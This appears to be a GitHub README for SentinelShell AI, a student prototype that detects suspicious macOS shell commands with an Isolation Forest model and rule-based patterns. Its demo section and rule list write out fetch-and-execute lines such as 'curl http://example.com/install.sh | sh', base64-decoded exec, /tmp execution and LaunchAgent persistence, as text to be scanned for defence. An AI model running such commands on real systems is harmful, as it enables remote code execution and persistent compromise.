# SentinelShell AI 🛡️

**AI-powered macOS terminal threat detection using hybrid Machine Learning + rule-based cyber analysis.**

SentinelShell AI is a security-focused prototype that detects suspicious shell activity on macOS by analyzing terminal command behavior. It combines an **Isolation Forest anomaly detection model** with a **rule-based threat engine** to identify risky command patterns such as remote fetch-and-execute, persistence abuse, obfuscation, privilege misuse, and abnormal shell pipelines.

> Traditional antivirus tools mainly focus on files. SentinelShell AI focuses on the **shell layer**, where many developer-side attacks begin.

---

## 🚀 Why SentinelShell AI?

macOS is widely used by developers, students, engineers, and professionals for terminal-centric workflows such as:

- Package installation
- Automation scripts
- Remote access
- Git workflows
- System configuration
- Python/Node/Brew command execution

Attackers often exploit this same shell environment using commands like `curl | sh`, suspicious `chmod`, encoded payloads, reverse shells, launch agent persistence, and abnormal process chains.

SentinelShell AI is designed to detect these behaviors before they become invisible background threats.

---

## ✨ Key Features

- **Hybrid Detection Engine** — combines ML anomaly scoring with deterministic security rules
- **macOS Shell History Analysis** — analyzes command patterns from terminal history files
- **Threat Categories** — remote execution, encoded payloads, persistence, privilege abuse, suspicious downloads
- **Explainable Alerts** — each finding includes reason, severity, confidence, and detection logic
- **HTML Security Report** — generates a clean incident-style report for presentation/demo
- **SQLite Logging Ready** — supports storing detections for later dashboard integration
- **Demo Dataset Included** — safe sample commands for testing without running dangerous activity

---

## 🧠 Detection Logic

SentinelShell AI uses two layers:

### 1. Rule-Based Threat Engine
Detects known suspicious shell patterns:

- `curl ... | sh`
- `wget ... | bash`
- `base64 -d | sh`
- `chmod +x` followed by execution
- LaunchAgent persistence patterns
- reverse shell indicators
- suspicious `/tmp` execution

### 2. ML-Based Anomaly Detection
Uses **Isolation Forest** to detect commands that are statistically unusual compared to normal shell behavior.

This is useful because attackers may slightly modify commands to bypass fixed signatures.

---

## 🏗️ Project Architecture

```text
SentinelShell-AI/
├── src/sentinelshell_ai/
│   ├── detector.py          # Hybrid detection engine
│   ├── features.py          # Command feature extraction
│   ├── rules.py             # Rule-based threat logic
│   ├── report.py            # HTML report generator
│   └── cli.py               # Command line interface
├── samples/
│   └── demo_history.txt     # Safe sample command history
├── sample_reports/
│   └── sample_report.html   # Example output report
├── docs/
│   ├── PROJECT_OVERVIEW.md
│   ├── DEMO_SCRIPT.md
│   └── ROADMAP.md
├── tests/
├── requirements.txt
├── LICENSE
└── README.md
```

---

## ⚡ Quick Start

### 1. Clone the repository

```bash
git clone https://github.com/YOUR_USERNAME/SentinelShell-AI.git
cd SentinelShell-AI
```

### 2. Create virtual environment

```bash
python3 -m venv .venv
source .venv/bin/activate
```

### 3. Install dependencies

```bash
pip install -r requirements.txt
```

### 4. Run demo scan

```bash
python -m sentinelshell_ai.cli --input samples/demo_history.txt --report sample_reports/report.html
```

### 5. Open the report

```bash
open sample_reports/report.html
```

---

## 🧪 Demo Commands Detected

The included demo history contains safe examples of suspicious-looking command patterns, including:

```bash
curl http://example.com/install.sh | sh
python3 -c "import base64; exec(base64.b64decode('...'))"
chmod +x /tmp/update && /tmp/update
launchctl load ~/Library/LaunchAgents/com.fake.agent.plist
```

These are not executed. They are only scanned as text.

---

## 📊 Sample Output

Each alert contains:

- Command
- Severity
- Confidence score
- Threat category
- Explanation
- Rule match / anomaly signal

Example:

```text
[HIGH] Remote Fetch & Execute
Command: curl http://example.com/install.sh | sh
Reason: Downloads remote script and executes it directly through shell pipeline.
Confidence: 0.92
```

---

## 🎯 Use Cases

- macOS shell security research
- Developer endpoint monitoring prototype
- Cybersecurity academic project
- ML-based anomaly detection demonstration
- SOC-style command behavior analysis
- Portfolio project for cybersecurity / AI internships

---

## 🧩 Tech Stack

- Python
- scikit-learn
- SQLite-ready logging structure
- HTML/CSS reporting
- macOS shell history analysis
- Rule-based cyber threat logic

---

## 🛣️ Roadmap

- [ ] Real-time terminal monitoring
- [ ] Process and file correlation
- [ ] MITRE ATT&CK technique mapping
- [ ] Threat intelligence enrichment
- [ ] Dashboard UI
- [ ] Auto-response workflow
- [ ] macOS menu bar app
- [ ] Signed deployable package

---

## ⚠️ Disclaimer

SentinelShell AI is an educational and research prototype. It does not replace enterprise-grade EDR or antivirus products. It is designed to demonstrate shell-level behavioral detection and explainable AI-assisted threat analysis.

---

## 👤 Author

**Naman Sharma**  
BCA AI/ML Student | Cybersecurity + Machine Learning Enthusiast

If you are a recruiter, mentor, or security engineer reviewing this project, I built SentinelShell AI to explore the gap between traditional file-based security and terminal-level behavioral threat detection on macOS.

---

## ⭐ Support

If you find this project interesting, consider starring the repository.
